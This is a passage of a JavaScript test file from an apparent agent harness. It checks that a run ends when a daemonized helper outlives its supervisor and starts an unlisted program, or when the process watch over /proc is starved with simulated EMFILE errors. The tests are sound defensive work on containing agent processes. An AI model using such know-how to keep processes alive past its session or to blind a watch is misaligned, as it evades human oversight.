  test(`(ownTools refused, helpers) a daemon whose supervisor has ended ${unlisted ? 'that then starts a program no entry names ends the run' : 'that starts only what is listed is a helper still: the control'}`, { skip }, async (t) => {
    const dir = scratch();
    const tree = daemonized(dir, { supervisor: 'sleep 1.5; exit 0', daemon: `sleep 3; ${unlisted ? `tail -f /dev/null & echo $! > "${join(dir, 'tail.pid')}"` : 'sleep 30 &'} wait`.replace('" wait', '"; wait') });
    t.after(tree.end);
    const { session, stop } = await openSession(t, tree.recipe, { tools: [tool('lookup', () => 'found')] });
    await session.send('go');
    const end = await ended(session);
    assert.ok(gone(tree.pid('supervisor')), 'its supervisor ended');
    if (unlisted) assert.match(String(end.error), new RegExp(`${ACP_CODES.ownToolRan}.*started a process of its own \\("tail"\\)`));
    else {
      assert.equal(end.status, 'completed', end.error);
      assert.ok(!gone(tree.pid('daemon')), 'the daemon runs');
      stop(new Error('done'));
    }
    await until(() => gone(tree.pid('daemon')) && (!unlisted || gone(tree.pid('tail'))), 'the daemon and what it started to end');
  });
}

for (const [what, spared] of [['the file kept open for its last look is enough to end it all', true], ['with that one taken too, the end is taken again until it can read', false]]) {
  test(`(ownTools refused, helpers) no file left to open ends the run and its helpers in a session of their own: ${what}`, { skip }, async (t) => {
    const tree = daemonized(scratch(), { supervisor: 'wait', daemon: 'sleep 30 & wait' });
    // Each read of /proc fails with EMFILE while `starved`; with `spared`, until the watch closes the file it kept.
    const real = { readdirSync: fs.readdirSync, readFileSync: fs.readFileSync, openSync: fs.openSync, closeSync: fs.closeSync };
    let starved = false;
    let failures = 0;
    const kept = new Set();
    for (const call of ['readdirSync', 'readFileSync']) fs[call] = (at, ...rest) => {
      if (starved && String(at).startsWith('/proc')) {
        failures += 1;
        throw Object.assign(new Error('EMFILE: too many open files'), { code: 'EMFILE' });
      }
      return real[call](at, ...rest);
    };
    fs.openSync = (at, ...rest) => {
      const fd = real.openSync(at, ...rest);
      if (at === '/dev/null') kept.add(fd);
      return fd;
    };
    fs.closeSync = (fd) => {
      if (kept.delete(fd) && spared) starved = false;
      return real.closeSync(fd);
    };
    const restore = () => {
      Object.assign(fs, real);
      syncBuiltinESMExports();
    };
    syncBuiltinESMExports();
    t.after(() => {
      restore();
      tree.end();
    });
    const { session } = await openSession(t, tree.recipe, { tools: [tool('lookup', () => 'found')] });
    await session.send('go');
    await until(() => tree.pid('daemon'), 'the daemon');
    await new Promise((resolve) => setTimeout(resolve, 500));
    const pids = [tree.pid('supervisor'), tree.pid('daemon')];
    starved = true;
    const end = await ended(session);
    assert.match(String(end.error), new RegExp(`${ACP_CODES.ownToolRan}: the watch of the processes below .* failed \\(EMFILE`));
    if (!spared) {
      await new Promise((resolve) => setTimeout(resolve, 300));
      assert.ok(failures > 3, `taken again while it cannot read (${failures} reads failed)`);
      starved = false;
    }
    // Read by the real calls: a read that fails here would pass for an end.
    await until(() => pids.every((pid) => gone(pid, real.readFileSync)), 'the supervisor and its daemon to end');
  });
}
